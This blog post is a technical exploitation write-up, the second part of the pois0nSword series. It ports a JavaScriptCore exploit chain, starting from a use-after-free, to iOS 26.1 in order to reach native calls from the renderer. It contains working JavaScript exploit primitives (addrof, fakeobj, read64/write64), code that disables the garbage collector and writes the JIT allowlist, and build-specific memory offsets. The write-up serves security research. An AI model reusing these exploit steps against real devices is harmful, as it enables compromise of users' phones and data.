---
title: pois0nSword: From Renderer R/W to Native Calls on iOS 26.1
url: https://varik.dev/blog/jsc/pois0nsword-native-calls
source: Over Security
date: 2026-12-29
fetch_date: 2026-12-30T08:51:48.162627
---

# pois0nSword: From Renderer R/W to Native Calls on iOS 26.1

[D4RK7ET](/)

[Blog](/blog)[Tags](/tags)[About](/about)

Published on
:   Monday, July 27, 2026

# pois0nSword: From Renderer R/W to Native Calls on iOS 26.1

Authors
:   * ![avatar](/static/images/avatar.png)

      Name
      :   Varik Matevosyan

      Twitter
      :   [@D4RK7ET](https://x.com/D4RK7ET)
    * ![avatar](/static/images/genericcoding.png)

      Name
      :   GenericCoding

      Twitter
      :   [@GenericCoding](https://x.com/GenericCoding)

# pois0nSword: From Renderer R/W to Native Calls on iOS 26.1

In [Part 1](https://varik.dev/blog/jsc/jsc-exploitation-primitives-part-1) we climbed a single out-of-bounds write to cage-free `read64`/`write64` inside the renderer. That OOB was planted by hand to keep the focus on the primitives; the real chain begins a step earlier, at the **CVE-2025-43529** use-after-free, whose freed `JSCell` we reclaim with a controlled object to get a type-confusion gadget - and it is that confusion we ride up to the same `read64`/`write64`. This post is the logical Part 2 of that first one - it picks up exactly where Part 1 left off, turning that read/write into an **arbitrary native call** inside the WebContent sandbox.

The road there is [pois0nSword](https://github.com/GenericCoding/pois0nSword) - [@GenericCoding](https://x.com/GenericCoding) started it as a port of the DarkSword chain to iOS 26.1. After the first post went up, GenericCoding reached out and I joined. From there we built it together, starting with exactly the two things Part 1 said were next: **disabling the GC** and the **PAC wall**. This post is our joint writeup of that port - a field report on what moving a chain from 18.6 to 26.1 really costs, where "the same technique" turns out to mean "the same idea, and about six new walls".

Everything here runs on a research device (`vphone`, iOS 26.1 build 23B85, iPhone17,3-class) against an already-patched bug. Treat every constant as a snapshot of that exact build. Since the first draft the same build has run the fcall end-to-end on a stock iPhone too; Step 10 covers the one embedder preference that silently disabled the trigger there.

**Jump to a part:**

* [Step 1 - Turning off the GC](#step-1---turning-off-the-gc) - and keeping R/W alive when the heap moves
* [Step 2 - The PAC wall](#step-2---the-pac-wall) - why you can't just overwrite a vtable anymore
* [Step 3 - The interpose primitive](#step-3---the-interpose-primitive) - dyld's own allocator does the write for us
* [Step 4 - Setting up the workers](#step-4---setting-up-the-workers) - you cannot park the thread you're standing on
* [Step 5 - dlopen on demand](#step-5---dlopen-on-demand) - hijacking the TextToSpeech bundle loader
* [Step 6 - Parking mid-dlopen](#step-6---parking-mid-dlopen) - `__cxa_atexit` as a tripwire
* [Step 7 - Three locks](#step-7---three-locks) - what 26.1 hardened, and how each one is beaten
* [Step 8 - The wake and the write](#step-8---the-wake-and-the-write) - forging a `Vector` on a frozen stack
* [Step 9 - From table to gadgets](#step-9---from-table-to-gadgets) - making ImageIO resolve our function pointers
* [Step 10 - slow\_fcall](#step-10---slow_fcall) - a phone-number scan that calls anything

## Step 1 - Turning off the GC

This is the direct continuation of where Part 1 stopped. All those fake cells - `changeArr`, the forged `StringImpl`, the hijacked butterflies - are landmines the moment the collector marks one. The blunt fix is to stop the collector entirely by clearing [`JSC::Heap::m_isSafeToCollect`](https://github.com/apple-oss-distributions/JavaScriptCore/blob/JavaScriptCore-7611.3.10.1.3/heap/Heap.h#L654):

```
const vm = read64(
  read64(addrof(globalThis) + structs.GlobalObject_toVM_a) + structs.GlobalObject_toVM_b
)
const heap = vm + structs.VM_heap
const isSafeToCollect = heap + structs.Heap_isSafeToCollect
write8(isSafeToCollect, 0n)
```

`collectIfNecessaryOrDefer` compares that byte against 1 and returns early when it isn't, so a single byte write disables every future cycle.

Two things worth saying out loud, because both cost us time.

**The offsets drift, and they drift independently.** On 23B85 the correct values are `offsetof(VM, heap) = 0xc0` and `offsetof(Heap, m_isSafeToCollect) = 0x259`. The published pois0nSword values were `0xc0` and `0x241`, and a local debug build had `0x2a1`. We burned a while assuming the base was wrong when it was the field, and then the reverse. Get both from the binary rather than from any writeup, including this one:

```
VM ctor    @ 0x197f9da8c :  add x0, x19, #0xc0 ; bl notifyIsSafeToCollect   -> heap = vm + 0xc0
collectIfNecessaryOrDefer @ 0x1980d0808 :  ldrb w8, [x0, #0x259] ; cmp #1 ; b.ne ret
```

**Disabling the GC is not the same as making your primitives immortal.** `m_isSafeToCollect = 0` only blocks *new* cycles. If a collection was already in flight when you flipped it, it finishes, and it will happily reclaim the dangling cell your whole R/W is built on. In practice we hit this because the heavy UAF grooming left a cycle running. The fix is a pre-flush right before the fakes become reachable:

```
for (let i = 0; i < 300; i++) new ArrayBuffer(0x100000)
await new Promise((r) => setTimeout(r, 50))
```

And later in the chain, when we start side-loading real dylibs into the process, the heap shifts hard enough that primitives can silently rot - a `read64` that returns stale garbage is far worse than one that crashes, because you act on the garbage. So the chain re-validates rather than trusts. The whole check is four assertions:

```
// 1. addrof / fakeobj are still inverse
const probe = { marker: 1.1 }
if (fakeobj(addrof(probe)) !== probe) return fail('fakeobj(addrof(o)) !== o')

// 2. read64 agrees with a TypedArray's own backing store (known address, known contents)
const t = new BigUint64Array(8)
const td = read64(addrof(t) + 0x10n) // m_vector
t[0] = 0x4142434445464748n
if (read64(td) !== 0x4142434445464748n) return fail('read64 != JS write')

// 3. write64 is visible from JS, and nothing truncates on the way through
write64(td + 8n, 0xcafef00dd00dfeedn)
if (t[1] !== 0xcafef00dd00dfeedn) return fail('write64 != JS read')

// 4. a value whose SHAPE we know independently: parseFloat's native implementation
//    must land inside the dyld shared cache
const exe = read64(addrof(parseFloat) + structs.JSFunction_executable)
const fn = noPAC(read64(exe + structs.NativeExecutable_function))
if (fn < 0x180000000n || fn >= 0x400000000n) return fail('native ptr not in shared cache')
```

The fourth check is the important one. The first three only show that the primitives agree with each other, and a broken primitive can still manage that - point `read64` at the wrong place and it will read and write its own garbage quite happily. The fourth one reads a value we already know the shape of from outside the exploit, so it catches a primitive that is confidently returning nonsense.

### And stop the JIT from recompiling under us

While we are freezing the runtime in place, we do the same to the JIT. Right after the slide is applied, stage 2 writes the JIT call-target allowlist:

```
write64(offsets.JavaScriptCore__jitAllowList_once, 0xffffffffffffffffn) // once = "already initialized"
write64(offsets.JavaScriptCore__jitAllowList + 8n, 1n)
```

It is easy to read that name backwards. `jitAllowlist` is not a switch that turns JIT *on* - it is a gate that decides which code blocks may be JIT-compiled at all. Every code block consults it through [`shouldJIT()`](https://github.com/apple-oss-distributions/JavaScriptCore/blob/eef51e0fbf4a4fa75a0e472d2480fa30c278e423/llint/LLIntSlowPaths.cpp#L349):

```
inline bool shouldJIT(CodeBlock* codeBlock) {
    if (!Options::bytecodeRangeToJITCompile().isInRange(codeBlock->instructionsSize())
        || !ensureGlobalJITAllowlist().contains(codeBlock))
        return false;
    return Options::useBaselineJIT();
}
```

A code block that is **not** in the allowlist gets `shouldJIT() == false`, and the runtime answers...